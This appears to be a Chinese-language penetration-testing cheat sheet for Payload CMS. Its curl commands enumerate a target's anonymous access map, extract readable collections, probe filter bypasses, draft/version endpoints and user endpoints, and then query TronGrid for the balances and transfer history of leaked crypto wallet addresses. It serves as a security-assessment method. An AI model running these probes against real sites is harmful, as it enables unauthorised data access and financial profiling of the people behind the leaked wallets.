# Payload CMS 匿名可读面枚举与信息泄露链上量化

## 1. 枚举权限矩阵（一步拿到全部集合的匿名权限地图）
```bash
curl -s 'https://TARGET/api/access' | python3 -m json.tool
# 关注三类：collection 级 read:true（无限制）、read.permission+where（条件公开）、create:true（匿名写）
# users 集合若仅 fields 部分字段 read:true，说明集合级 read 未开，但 depth 填充关系时按字段权限裁剪
```

## 2. 逐集合提取 + 升级探测
```bash
# 提取可读集合数据
curl -s 'https://TARGET/api/<collection>?limit=100&depth=1'
# where 覆盖测试（Payload 会把 ACL 的 where AND 进查询，正常应返回空/受限）
curl -s 'https://TARGET/api/posts?where[status][not_equals]=published'
# versions/drafts 独立鉴权，单独测
curl -s 'https://TARGET/api/posts/versions?limit=1'
curl -s 'https://TARGET/api/users?limit=3'      # 期望 403
# 404 Route not found = 集合不存在；403 您无权执行此操作 = 集合存在但拒读
# 用这个区分"隐藏集合"与"存在但锁定"
```

## 3. 泄露加密地址的链上量化（把 info-leak 变成可核对数字）
```bash
# TronGrid 免 key：账户余额/持仓
curl -s 'https://api.trongrid.io/v1/accounts/T<addr>' | jq '.data[0].balance, .data[0].trc20'
# 最近 200 笔 TRC20 转账（统计时间窗与流水规模）
curl -s 'https://api.trongrid.io/v1/accounts/T<addr>/transactions/trc20?limit=200&only_confirmed=true'
# USDT 合约地址：TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t
# Tronscan API (apilist.tronscanapi.com) 有反爬，非 JSON 响应，别浪费时间重试
```

## 坑
- depth=1 填充 user 关系不一定带出用户 PII：Payload 关系填充按目标集合字段级 read 权限裁剪，users 未开放时只回 id。
- `?draft=true` 不等于能读草稿；草稿走 versions 端点，鉴权独立。
- /api/access 本身匿名可读就是枚举地图，建议报告里单列。
- 判定"利用上限=情报"之前，把矩阵列的集合全部过一遍 + 矩阵外 404 验证，才能说"已穷尽"。